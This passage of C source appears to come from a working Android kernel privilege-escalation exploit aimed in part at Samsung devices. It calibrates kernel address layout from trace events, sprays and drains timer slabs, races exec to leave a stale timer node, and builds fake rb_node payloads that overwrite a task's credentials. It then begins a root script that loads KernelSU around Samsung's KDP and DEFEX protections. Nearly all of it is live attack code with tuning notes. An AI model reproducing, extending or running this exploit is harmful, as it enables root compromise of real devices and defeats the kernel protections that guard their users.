                best = j;
        if (best < 0)
            break;
        logf("[-]   observed call_site=%#llx offset=%#llx count=%d\n", key[best],
             key[best] & 0xfffULL, cnt[best]);
        cnt[best] = -1;
    }
    if (same_off)
        logf("[-] confirm timer_site against the trace at F9 and check for a "
             "second same-size allocation at that page offset; do not widen "
             "the match\n");
    else
        logf("[-] this kernel's text layout differs from the profile's; "
             "timer_site must be re-derived from this device's boot.img\n");
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        if (!is_kernel_ptr(ptr) || u64(b, i + ALLOC_PTR_TO_REQ) != CRED_REQ ||
            u64(b, i + ALLOC_PTR_TO_REQ + 8) != CRED_ALLOC)
            continue;
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found)
        {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out)
{
    int found = 0;
    unsigned long long want = vote_site(b, n, pid, COPY_PROCESS_PAGE_OFF,
                                        task_size_ok);

    if (!want)
        return 0;
    for (size_t i = 8; i + 40 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        if (site != want)
            continue;
        ptr = u64(b, i + 8);
        req = u64(b, i + ALLOC_REQ_OFF);
        alloc = u64(b, i + ALLOC_REQ_OFF + 8);
        if (!is_kernel_ptr(ptr) || !task_size_ok(req, alloc))
            continue;
        *out = ptr;
        found++;
    }
    return found;
}



struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type;
};

/*
 * Page event ids are assigned at boot.  events/kmem/<event>/id states them
 * outright but is 0440 root:root, so on most builds it cannot be read from
 * the shell domain; read it when possible and otherwise learn both ids from
 * a capture.  The capture allocates anonymous pages and frees them again, so
 * nearly every pfn is seen as alloc-then-free; the id pair that the majority
 * of pfns agree on is the answer.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (m == MAP_FAILED)
    {
        trace_stop();
        return -1;
    }
    for (size_t i = 0; i < len; i += PAGE)
        m[i] = 1;
    munmap(m, len);
    usleep(30000);
    trace_stop();

    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return -1;
    for (size_t i = 16; i + 12 <= (size_t)n; i += 4)
    {
        unsigned long long pfn = u64(raw, i);
        unsigned order, type;

        if (pfn >= (1ULL << 26))
            continue;
        order = u32(raw, i + 8);
        if (order > 10)
            continue;
        if (u32(raw, i - 4) != (unsigned)me)
            continue;
        type = u32(raw, i - 8) & 0xffff;
        if (!type || type > 1024)
            continue;
        for (int k = 0; k < np; k++)
        {
            if (pairs[k].pfn == pfn)
            {
                if (!pairs[k].alloc_type)
                    pairs[k].alloc_type = type;
                else if (!pairs[k].free_type)
                    pairs[k].free_type = type;
                goto next;
            }
        }
        if (np < 2048)
        {
            pairs[np].pfn = pfn;
            pairs[np].alloc_type = type;
            /* A pfn whose free record never lands inside the capture window
             * must stay ineligible for selection.  Without this, free_type
             * holds stack garbage, the `alloc_type != free_type` test passes,
             * and the garbage is reported as page_free -- which leaves
             * scan_reclaim() watching an event that never fires. */
            pairs[np].free_type = 0;
            np++;
        }
    next:;
    }

    {
        /*
         * Vote for the (alloc, free) id pair by how many pfns agree, not by
         * how many records one pfn has.
         *
         * The old code took the pair of the single pfn with the most
         * records.  A pfn can legitimately have three: direct reclaim run in
         * this task's context during a page fault frees a page cache page
         * (common_pid is the faulting task), the next fault is handed that
         * same pfn, and munmap frees it again -- free, alloc, free.  That
         * pair inverts the two ids, outvotes the ~1024 ordinary two-record
         * pfns, and leaves `g_t_page_alloc` pointing at mm_page_free.  The
         * calibration burst is all allocations, so vote_base() then finds
         * zero page records and prints `best=0 count=0` with a perfectly
         * good slab geometry and timer_site.  One pfn must not outvote a
         * thousand: count agreeing pfns instead.
         */
        struct id_vote
        {
            unsigned a, f;
            int n;
        } vote[32];
        int nv = 0, best = -1;
        unsigned file_a = 0, file_f = 0;
        int have_file;

        for (int k = 0; k < np; k++)
        {
            int j;

            if (!pairs[k].alloc_type || !pairs[k].free_type ||
                pairs[k].alloc_type == pairs[k].free_type)
                continue;
            for (j = 0; j < nv; j++)
                if (vote[j].a == pairs[k].alloc_type &&
                    vote[j].f == pairs[k].free_type)
                {
                    vote[j].n++;
                    break;
                }
            if (j == nv && nv < (int)(sizeof(vote) / sizeof(vote[0])))
            {
                vote[nv].a = pairs[k].alloc_type;
                vote[nv].f = pairs[k].free_type;
                vote[nv].n = 1;
                nv++;
            }
        }
        for (int j = 0; j < nv; j++)
            if (best < 0 || vote[j].n > vote[best].n)
                best = j;

        have_file = !event_id("mm_page_alloc", &file_a) &&
                    !event_id("mm_page_free", &file_f) && file_a != file_f;
        if (best < 0 && !have_file)
        {
            logf("[-] page event ids not found (records=%zu pairs=%d)\n",
                 (size_t)n, np);
            return -1;
        }
        if (best >= 0)
        {
            g_t_page_alloc = vote[best].a;
            g_t_page_free = vote[best].f;
        }
        if (have_file)
        {
            if (best >= 0 && (file_a != g_t_page_alloc ||
                              file_f != g_t_page_free))
                logf("[!] page event ids: capture voted alloc=%u free=%u, "
                     "tracefs says alloc=%u free=%u; using tracefs\n",
                     g_t_page_alloc, g_t_page_free, file_a, file_f);
            g_t_page_alloc = file_a;
            g_t_page_free = file_f;
        }
        logf("[ids] page_alloc=%u page_free=%u pairs=%d\n", g_t_page_alloc,
             g_t_page_free, np);
    }
    return 0;
}

/*
 * Vote the linear-map base from the target's timer slabs and same-PID
 * slab-order page_alloc pfns.  Partial-slab pairings are noise; the true
 * base wins by roughly one vote per slab.
 */
struct base_slot
{
    unsigned long long key;
    int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
                                     const unsigned long long *ptrs, int nrec,
                                     int *out_slabs, int *out_pfns)
{
    enum
    {
        MAXS = 256,
        MAXP = 512,
        HBITS = 16,
        HSIZE = 1 << HBITS
    };
    unsigned long long slabs[MAXS], pfns[MAXP];
    static struct base_slot tab[HSIZE];
    int ns = 0, np = 0;
    unsigned long long best_base = 0, best_cnt = 0;

    memset(tab, 0, sizeof(tab));
    for (int i = 0; i < nrec && ns < MAXS; i++)
    {
        unsigned long long s = ptrs[i] & SLAB_MASK;
        int dup = 0;

        for (int j = 0; j < ns; j++)
            if (slabs[j] == s)
            {
                dup = 1;
                break;
            }
        if (!dup)
            slabs[ns++] = s;
    }
    for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4)
    {
        unsigned long long pfn = u64(b, i);
        int dup = 0;

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != (int)SLAB_ORDER ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        for (int j = 0; j < np; j++)
            if (pfns[j] == pfn)
            {
                dup = 1;
                break;
            }
        if (!dup)
            pfns[np++] = pfn;
    }
    for (int i = 0; i < ns; i++)
    {
        for (int j = 0; j < np; j++)
        {
            unsigned long long base = slabs[i] - (pfns[j] << PAGE_SHIFT);
            unsigned h = (unsigned)((base >> PAGE_SHIFT) * 2654435761u) &
                         (HSIZE - 1);

            for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1))
            {
                if (!tab[h].key)
                {
                    tab[h].key = base;
                    tab[h].cnt = 1;
                    break;
                }
                if (tab[h].key == base)
                {
                    tab[h].cnt++;
                    break;
                }
            }
        }
    }
    for (int i = 0; i < HSIZE; i++)
        if (tab[i].key && (unsigned long long)tab[i].cnt > best_cnt)
        {
            best_cnt = tab[i].cnt;
            best_base = tab[i].key;
        }
    *out_slabs = ns;
    *out_pfns = np;
    return best_cnt >= 8 ? best_base : 0;
}

/*
 * Vote the linear-map base for one candidate slab geometry.  The configured
 * slab_order/slab_size is only a profile hint: SLUB derives the real order
 * from the device's possible-CPU count, so a phone can differ from the QEMU
 * boot used to validate the profile even on the same kernel.  calibrate_base()
 * runs this for each order and keeps the geometry with the strongest vote.
 */
static unsigned long long vote_base(const unsigned char *b, size_t n, int pid,
                                    const unsigned long long *ptrs, int nrec,
                                    unsigned order, unsigned long long size,
                                    unsigned long long *out_count)
{
    unsigned long long hist[64] = {0}, hcnt[64] = {0};
    unsigned long long recent[64];
    unsigned long long mask = ~(size - 1);
    unsigned long long best = 0, bestc = 0;
    int hc = 0, rn = 0;

    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        unsigned long long pfn = u64(b, i);

        if (pfn >= (1ULL << 26) || (int)u32(b, i + 8) != (int)order ||
            u32(b, i - 4) != (unsigned)pid ||
            (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        if (rn == 64)
            memmove(recent, recent + 1, 63 * sizeof(recent[0])), rn--;
        recent[rn++] = pfn;
    }
    for (int i = 0; i < nrec; i++)
    {
        unsigned long long slab = ptrs[i] & mask;

        for (int j = 0; j < rn; j++)
        {
            unsigned long long base = slab - (recent[j] << PAGE_SHIFT);
            int f = 0;

            for (int k = 0; k < hc; k++)
                if (hist[k] == base)
                {
                    hcnt[k]++;
                    f = 1;
                    break;
                }
            /*
             * A candidate that does not fit must still be counted: the
             * previous version dropped every vote past the 64th distinct
             * key, so on a busy allocator the true base (which arrives
             * early, from the dense run of *this* slab) could lose to a
             * spurious key that kept getting recounts.  Evict the weakest
             * entry instead of ignoring the vote.
             */
            if (!f)
            {
                if (hc < 64)
                {
                    hist[hc] = base;
                    hcnt[hc] = 1;
                    hc++;
                }
                else
                {
                    int min_k = 0;

                    for (int k = 1; k < hc; k++)
                        if (hcnt[k] < hcnt[min_k])
                            min_k = k;
                    if (hcnt[min_k] == 1)
                        continue; /* nothing worth evicting */
                    hist[min_k] = base;
                    hcnt[min_k] = 1;
                }
            }
        }
    }
    for (int k = 0; k < hc; k++)
        if (hcnt[k] > bestc)
        {
            bestc = hcnt[k];
            best = hist[k];
        }
    *out_count = bestc;
    return best;
}

static unsigned long long calibrate_base(unsigned char *raw)
{
    unsigned long long ptrs[512];
    unsigned long long site0 = 0;
    int made = 0, me = getpid();
    long n;
    long free_objs = slab_free_objects();

    /*
     * Fill every object SLUB is already holding before the measured burst.
     *
     * The base vote pairs a timer slab with the mm_page_alloc that created
     * it, so it can only see slabs allocated *during* the window.  A warm
     * cache breaks that: after any earlier exploit run, posix_timers_cache
     * has free objects in existing slabs, so timer_create() hands those out
     * and SLUB allocates nothing.  The vote then sees only the handful of
     * pages that happen to be needed, which on this device is the classic
     * `count=31 order=0` (one 8K slab's worth of allocations still produced
     * a few 4K page events), instead of the `count=483 order=1` a cold
     * cache gives.  Consuming the free objects first restores the cold
     * profile, so the order that wins is the real one.
     *
     * The throwaway timers are never deleted: their objects stay owned by
     * this process for the rest of the run, which is exactly what the
     * exploit wants anyway (it pre-fills 4096 more later).
     */
    if (free_objs > 0 && free_objs < 1 << 20)
    {
        timer_t *drain = calloc((size_t)free_objs + 8, sizeof(*drain));
        int n_d = 0;

        if (drain)
        {
            struct sigevent ev;

            memset(&ev, 0, sizeof(ev));
            ev.sigev_notify = SIGEV_NONE;
            for (long i = 0; i < free_objs + 8; i++)
            {
                if (timer_create(CLOCK_MONOTONIC, &ev, &drain[n_d]))
                    break;
                n_d++;
            }
            logf("[base] drained %d free timers (slab free was %ld)\n", n_d,
                 free_objs);
            /* Keep the array: the objects must stay allocated, so it is
             * deliberately not freed. */
        }
    }

    trace_start();
    for (int i = 0; i < 512; i++)
    {
        struct sigevent ev;
        timer_t t;

        memset(&ev, 0, sizeof(ev));
        ev.sigev_notify = SIGEV_NONE;
        if (timer_create(CLOCK_MONOTONIC, &ev, &t))
            break;
        made++;
    }
    usleep(3000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 32u << 20);
    if (n <= 0)
        return 0;

    {
        int c = scan_timer_allocs(raw, (size_t)n, me, ptrs, 512, &site0);
        unsigned long long best = 0, bestc = 0;
        unsigned best_order = SLAB_ORDER;
        unsigned long long best_size = SLAB_SIZE;
        unsigned si_order = 0;
        unsigned long si_size = 0, si_obj = 0, si_per = 0;
        int have_si = slabinfo_geometry(&si_order, &si_size, &si_obj,
                                        &si_per) == 0;

        if (c == 0)
            explain_timer_scan(raw, (size_t)n, me);

        /*
         * /proc/slabinfo is authoritative when it is readable: pagesperslab
         * states the SLUB order outright, while the vote below only infers
         * it and has been observed to lock onto the wrong exponent (order 0
         * on a 31-object order-1 slab), which silently shifts every offset
         * by half a slab.  Use it directly and keep the vote for the case
         * where slabinfo is not readable.
         */
        if (have_si && si_size && si_order <= 3)
        {
            if ((unsigned long long)si_size != SLAB_SIZE ||
                si_order != (unsigned)SLAB_ORDER)
            {
                logf("[!] slab geometry mismatch: conf order=%u size=%#llx, "
                     "slabinfo order=%u size=%#lx (obj=%lu per=%lu); "
                     "using slabinfo geometry\n",
                     SLAB_ORDER, (unsigned long long)SLAB_SIZE, si_order,
                     si_size, si_obj, si_per);
                g_cfg.slab_order = si_order;
                g_cfg.slab_size = si_size;
            }
            else
                logf("[+] slab geometry confirmed by slabinfo: order=%u "
                     "size=%#lx obj=%lu per=%lu\n", si_order, si_size,
                     si_obj, si_per);
            best_order = si_order;
            best_size = si_size;
        }
        if (have_si && si_obj && si_obj != (unsigned long)TIMER_ALLOC)
            logf("[!] posix_timers_cache objsize=%lu but conf timer_alloc="
                 "%#llx; the profile is wrong for this kernel\n", si_obj,
                 (unsigned long long)TIMER_ALLOC);
        /*
         * No slabinfo: derive the order from the captured addresses instead
         * of trusting a vote.  This keeps the run working when userspace
         * leaves the file 0400 or another access-chain link denies shell.
         */
        if (!have_si && c > 0)
        {
            unsigned d_order = derive_order_from_ptrs(ptrs, c, TIMER_ALLOC);
            unsigned long long d_size =
                (unsigned long long)PAGE << d_order;

            if (d_order != (unsigned)SLAB_ORDER)
                logf("[!] slabinfo unreadable; address periodicity says "
                     "order=%u size=%#llx, conf says order=%u size=%#llx; "
                     "using the derived geometry\n", d_order, d_size,
                     SLAB_ORDER, (unsigned long long)SLAB_SIZE);
            else
                logf("[+] slabinfo unreadable; address periodicity confirms "
                     "order=%u size=%#llx\n", d_order, d_size);
            g_cfg.slab_order = d_order;
            g_cfg.slab_size = d_size;
            best_order = d_order;
            best_size = d_size;
        }

        for (unsigned order = 0; order <= 3; order++)
        {
            unsigned long long size = (unsigned long long)PAGE << order;
            unsigned long long cnt = 0;
            unsigned long long base = vote_base(raw, (size_t)n, me, ptrs, c,
                                                order, size, &cnt);

            /*
             * With slabinfo in hand, only accept the vote for the real
             * geometry; a stronger vote for another order is the very
             * mistake this guard exists to reject.
             */
            if (have_si && si_size && order != si_order)
                continue;
            if (cnt > bestc)
            {
                best = base;
                bestc = cnt;
                best_order = order;
                best_size = size;
            }
        }
        /*
         * Fall back to a vote on *any* order when the real geometry produced
         * none.  This happens if the drain above could not force new slabs
         * (a very small or very full cache): the geometry stays whatever
         * slabinfo said, and only the linear-map base is borrowed from
         * another order's pairing.  The base is a property of the direct map,
         * not of the slab, so a base voted at the wrong order is still the
         * right base once a slab was matched at all; using it is strictly
         * better than failing calibration and never reaching a plant.
         */
        if (bestc < 4 && have_si)
        {
            for (unsigned order = 0; order <= 3; order++)
            {
                unsigned long long size = (unsigned long long)PAGE << order;
                unsigned long long cnt = 0;
                unsigned long long base =
                    vote_base(raw, (size_t)n, me, ptrs, c, order, size, &cnt);
                int agree = 0;

                if (cnt <= bestc)
                    continue;
                if (!(have_si && si_size) || order == si_order)
                    agree = 1;
                if (!agree)
                    logf("[!] base fallback: order=%u votes=%llu while the "
                         "real slab order is %u; using the base only\n",
                         order, cnt, si_order);
                best = base;
                bestc = cnt;
            }
        }
        if (best < LINEAR_MIN || best > LINEAR_MAX)
            bestc = 0;
        if (!have_si && bestc >= 4 &&
            (best_order != SLAB_ORDER || best_size != SLAB_SIZE))
        {
            logf("[!] slab geometry mismatch: conf order=%u size=%#llx, "
                 "vote order=%u size=%#llx; using voted geometry\n",
                 SLAB_ORDER, (unsigned long long)SLAB_SIZE, best_order,
                 best_size);
            g_cfg.slab_order = best_order;
            g_cfg.slab_size = best_size;
        }
        logf("[base] made=%d site=%#llx slide=%#llx best=%#llx count=%llu "
             "order=%u size=%#llx\n",
             made, site0, site0 ? site0 - STATIC_TIMER_SITE : 0, best, bestc,
             best_order, best_size);
        /*
         * The base is a physical-page anchor, not just a diagnostic: when
         * pair_slab_pfn() finds no positional page, run_plant() derives the
         * victim pfn as (V - g_base) >> PAGE_SHIFT and writes there.  A vote
         * of 1..3 pairs cannot be told apart from a coincidental (slab, page)
         * pairing, so a slabinfo-confirmed geometry does NOT make such a base
         * safe to use -- only the geometry is confirmed, never the pairing.
         * Fail calibration instead; plant_base() (floor 8) recomputes the base
         * from the real capture on every plant and is the path that is meant
         * to survive a warm cache.
         */
        if (bestc < 4)
            return 0;
        /*
         * The fake endgame resolves symbols by slide before its first plant
         * (DEFEX creds_hash, selinux_state), so the slide has to exist here.
         * run_plant() recomputes it from the site it captures, which stays
         * authoritative per write; this is only the pre-plant value.
         */
        if (site0)
            g_slide = site0 - STATIC_TIMER_SITE;
        return best;
    }
}

static void kick_rss(void)
{
    size_t n = (size_t)32 << 20;
    char *p = mmap(NULL, n, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

    if (p == MAP_FAILED)
        return;
    for (size_t i = 0; i < n; i += PAGE)
        p[i] = 1;
    munmap(p, n);
}

static timer_t *g_prefill;

static void prefill_timers(int n)
{
    struct sigevent ev;

    g_prefill = calloc((size_t)n, sizeof(*g_prefill));
    if (!g_prefill)
        return;
    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    for (int i = 0; i < n; i++)
    {
        if (timer_create(CLOCK_MONOTONIC, &ev, &g_prefill[i]))
            break;
    }
}

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    g_frag_base = base;
    g_frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&g_locker_cpu, 1);
    (void)x;
    pin(slot ? 3 : 1);
    while (!atomic_load(&g_go) && !atomic_load(&g_abort))
        sched_yield();
    if (atomic_load(&g_abort))
        _exit(0);
    atomic_fetch_add(&g_locker_started, 1);
    while (!atomic_load(&g_stop) && !atomic_load(&g_abort))
    {
        syscall(SYS_mprotect, g_frag_base, g_frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    pin(2);
    while (!(tid = atomic_load(&g_exec_tid)) && !atomic_load(&g_abort))
        sched_yield();
    if (atomic_load(&g_abort))
        _exit(0);
    tgid = atomic_load(&g_target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    /*
     * Strict (vivo) plants need the lockers to stay contending until the
     * dying task is actually gone: if they stop right after the SIGKILL,
     * the exec can race through exec_mmap and posix_cpu_timers_exit before
     * the slab is reclaimed, leaving no stale node to reap.
     */
    if (g_strict_plant)
    {
        for (int i = 0; i < 2000; i++)
        {
            char path[48], buf[256];
            int fd;

            snprintf(path, sizeof(path), "/proc/%d/stat", tgid);
            fd = open(path, O_RDONLY);
            if (fd >= 0)
            {
                ssize_t n = read(fd, buf, sizeof(buf) - 1);

                close(fd);
                if (n > 0)
                {
                    char *p;

                    buf[n] = 0;
                    p = strrchr(buf, ')');
                    if (p && p[1] == ' ' && p[2] == 'Z')
                        break;
                }
            }
            if (syscall(SYS_tgkill, tgid, tgid, 0) < 0 && errno == ESRCH)
                break;
            usleep(200);
        }
    }
    atomic_store(&g_stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(g_ready_w, &b, 1) != 1)
    {
        atomic_store(&g_abort, 1);
        _exit(117);
    }
    if (read(g_ack_r, &ack, 1) != 1)
    {
        atomic_store(&g_abort, 1);
        _exit(118);
    }

    if (g_defer_arm)
    {
        /* PLANT_PTR: sigevent is fixed at timer_create(); create every
         * timer victim-shaped and arm only the one the parent selects. */
        for (int i = 0; i < NTIMERS; i++)
            if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev_victim,
                             &g_timers[i]))
            {
                atomic_store(&g_abort, 1);
                _exit(120);
            }
    }
    else
    {
        for (int i = 0; i < NTIMERS; i++)
        {
            struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
            if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &g_timers[i]))
            {
                atomic_store(&g_abort, 1);
                _exit(120);
            }
            if (i == VICTIM_IDX && !g_probe && !g_defer_arm &&
                timer_settime(g_timers[i], 0, &dormant, NULL))
            {
                atomic_store(&g_abort, 1);
                _exit(121);
            }
        }
    }
    {
        int tid = (int)syscall(SYS_gettid);
        if (write(g_tid_w, &tid, sizeof(tid)) != sizeof(tid))
        {
            atomic_store(&g_abort, 1);
            _exit(122);
        }
    }
    {
        int pick = 0;

        /* The parent validates every timer allocation and selects the
         * victim index (fixed VICTIM_IDX, or any full slab for PLANT_PTR).
         * A bad or missing selection exits here, before exec, so no stale
         * timer or zombie is created. */
        alarm(30);
        if (g_pick_r >= 0)
        {
            if (read(g_pick_r, &pick, sizeof(pick)) != sizeof(pick))
            {
                alarm(0);
                atomic_store(&g_abort, 1);
                _exit(124);
            }
        }
        else
            pick = VICTIM_IDX + 1;
        alarm(0);
        if (pick <= 0 || pick > NTIMERS)
        {
            atomic_store(&g_abort, 1);
            _exit(125);
        }
        if (g_defer_arm &&
            timer_settime(g_timers[pick - 1], 0, &dormant, NULL))
        {
            atomic_store(&g_abort, 1);
            _exit(121);
        }
        atomic_store(&g_exec_tid, (int)syscall(SYS_gettid));
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (g_timer_go_r >= 0)
    {
        char tgo;

        if (read(g_timer_go_r, &tgo, 1) != 1)
        {
            atomic_store(&g_abort, 1);
            _exit(124);
        }
    }
    atomic_store(&g_go, 1);
    while (atomic_load(&g_locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&g_target_tgid, (int)getpid());
    pin(2);
    if (prepare_fragmented_range())
    {
        atomic_store(&g_abort, 1);
        _exit(110);
    }
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
        {
            atomic_store(&g_abort, 1);
            _exit(111);
        }
    if (spawn_vm_helper(killer_fn) < 0)
    {
        atomic_store(&g_abort, 1);
        _exit(112);
    }
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
    {
        atomic_store(&g_abort, 1);
        _exit(114);
    }
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    /*
     * The child must read the go byte, wait for the lockers, spin, execve,
     * and the exec'd image then runs main() as far as its argv[0] check,
     * which mallocs 48 MB first.  That is far more than the original 400 ms
     * budget, so poll for 20 s before giving up.
     */
    for (int i = 0; i < 100000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed slab page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/*
 * Multi-page rb_node payload.  A send of up to 8 pages is copied into page
 * fragments starting at offset 0 of each page, so a node at V+0x78 can land
 * at page q of the send for q=0..7.  Cover every q; the copy is identical
 * for order-0/1/2/3 allocations and fallback fragments.
 */
static void build_nodes(unsigned char *buf, size_t len, unsigned long long V,
                        unsigned long long A, unsigned long long target,
                        int kind)
{
    size_t base = (size_t)(V & (PAGE - 1));
    size_t node = (size_t)TIMER_NODE_OFF;

    memset(buf, 0, len);
    for (int q = 0; q < 8; q++)
    {
        size_t off = (size_t)q * (size_t)PAGE + base + node;

        if (off + 0x18 > len)
            break;
        *(unsigned long long *)(buf + off + 0x00) =
            (kind == PLANT_PTR) ? A : 0;
        *(unsigned long long *)(buf + off + 0x08) = 0;
        *(unsigned long long *)(buf + off + 0x10) = target;
    }
}

/*
 * Android's global runtime variables. init exports them at boot
 * (init.environ.rc, derive_classpath), and ART needs them: without
 * BOOTCLASSPATH, app_process exits without output. The root child is
 * exec'd with a minimal envp, so the stage script would hand ksud late-load,
 * and through it every module script and daemon, an environment without
 * them. This process was started from Shizuku or adb and still has them:
 * write them into the script.
 */
static void write_runtime_env(int fd)
{
    static const char *const keys[] = {
        "BOOTCLASSPATH", "DEX2OATBOOTCLASSPATH", "SYSTEMSERVERCLASSPATH",
        "STANDALONE_SYSTEMSERVER_JARS", "ANDROID_RUNTIME_ROOT",
        "ANDROID_ART_ROOT", "ANDROID_I18N_ROOT", "ANDROID_TZDATA_ROOT",
        "ANDROID_ASSETS", "ANDROID_STORAGE", "EXTERNAL_STORAGE",
        "ASEC_MOUNTPOINT", NULL};

    for (const char *const *k = keys; *k; k++)
    {
        const char *v = getenv(*k);

        if (!v || !*v || strpbrk(v, "'\n\r"))
            continue;
        (void)!write(fd, "export ", 7);
        (void)!write(fd, *k, strlen(*k));
        (void)!write(fd, "='", 2);
        (void)!write(fd, v, strlen(v));
        (void)!write(fd, "'\n", 2);
    }
}

/*
 * Samsung endgame, ported from SamTimer / BuSung-dev Root-My-Galaxy:
 *
 *   - the worker is already in u:r:init:s0 and has bind-mounted the ksud the
 *     app downloaded for this build over /system/bin/logcat in a private
 *     mount namespace, so KDP does not SIGKILL a directly-exec'ed
 *     kdp-variant ksud;
 *   - the manager package is pinned (me.weishu.kernelsu), so there is no
 *     pm/find/unzip ladder and no --version probe (a direct exec gets
 *     KDP-killed and only adds noise).  The ksud and module are downloaded
 *     together for the manager family the user picked in the app;
 *   - both published ksud builds support --kmi/--allow-shell; --allow-shell
 *     is required because the app's user service runs as the shell user and
 *     drives `su -c` for every post-load command;
 *   - SELinux is left to ksud's own restore.  Re-enforcing from userspace
 *     races ksud and can kill system_server on OneUI.
 */
static void write_ksu_script_samsung(void)
{
    static const char script_head[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] begin uid=$(id -u) enf=$(getenforce)\"\n"
        "echo \"[ksu] ctx=$(cat /proc/self/attr/current 2>/dev/null)\"\n"
        "PKG='";
    static const char script_tail[] =
        "KSUD=/data/local/tmp/w/ksud\n"
        "[ -x \"$KSUD\" ] || KSUD=/data/local/tmp/ksud\n"
        "if [ ! -x \"$KSUD\" ]; then\n"
